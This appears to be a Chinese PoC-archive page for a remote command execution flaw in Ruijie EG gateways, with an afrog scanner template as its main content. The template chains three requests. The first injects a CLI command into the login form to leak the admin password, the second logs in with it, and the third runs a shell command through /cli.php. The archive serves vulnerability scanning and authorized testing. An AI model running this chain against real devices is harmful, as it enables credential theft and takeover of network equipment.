---
title: 'ruijie-eg-cli-rce: ruijie-eg-cli-rce'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: ruijie-eg-cli-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-eg-cli-rce.yaml
biupoc_url: https://poc.biu.life/ti/5RKIdvc-7nbeOS8XOgbJV13bjmthfrm11bnbBwZLP7iUB87wC4BPfg6pjDV0Gg
references:
- https://github.com/chaitin/xray/blob/master/pocs/ruijie-eg-cli-rce.yml
- https://www.anquanke.com/post/id/275480
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://www.exploit-db.com/exploits/50930
- https://www.exploit-db.com/exploits/51727
- https://nvd.nist.gov/vuln/detail/CVE-2023-34644
- https://www.ruijie.com.cn/gy/xw-aqtg-gw/91389/
- https://www.sentinelone.com/vulnerability-database/cve-2024-52324/
- https://itwire.com/guest-articles/guest-research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices.html
---

# ruijie-eg-cli-rce: ruijie-eg-cli-rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5RKIdvc-7nbeOS8XOgbJV13bjmthfrm11bnbBwZLP7iUB87wC4BPfg6pjDV0Gg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruijie-eg-cli-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ruijie eg cli rce

## PoC

```yaml
id: ruijie-eg-cli-rce

info:
  name: ruijie-eg-cli-rce
  author: Jarcis
  severity: high
  verified: true
  description: |-
    ruijie eg cli rce
  tags: ruijie,cli,rce
  created: 2023/08/13

set:
  r1: randomInt(8000, 10000)
  r2: randomInt(8000, 10000)
rules:
  r0:
    request:
      method: POST
      path: /login.php
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        username=admin&password=admin?show+webmaster+user
    expression: response.status == 200 && response.content_type.contains("text/json")
    output:
      search: '"{\"data\":\".*admin\\s?(?P<password>[^\\\\\"]*)".bsubmatch(response.body)'
      password: search["password"]
  r1:
    request:
      method: POST
      path: /login.php
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        username=admin&password={{password}}
    expression: response.status == 200 && response.content_type.contains("text/json") && response.headers["set-cookie"].contains("user=admin") && response.body.bcontains(b"{\"data\":\"0\",\"status\":1}")
  r2:
    request:
      method: POST
      path: /cli.php?a=shell
      body: |
        notdelay=true&command=expr {{r1}} * {{r2}}
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_ruijie-eg-cli-rce-ruijie-eg-cli-rce.yaml`](../../pocs/2025/2025_ruijie-eg-cli-rce-ruijie-eg-cli-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-eg-cli-rce.yaml
- https://github.com/chaitin/xray/blob/master/pocs/ruijie-eg-cli-rce.yml
- https://www.anquanke.com/post/id/275480
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://www.exploit-db.com/exploits/50930
- https://www.exploit-db.com/exploits/51727
- https://nvd.nist.gov/vuln/detail/CVE-2023-34644
- https://www.ruijie.com.cn/gy/xw-aqtg-gw/91389/
- https://www.sentinelone.com/vulnerability-database/cve-2024-52324/
- https://itwire.com/guest-articles/guest-research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices.html
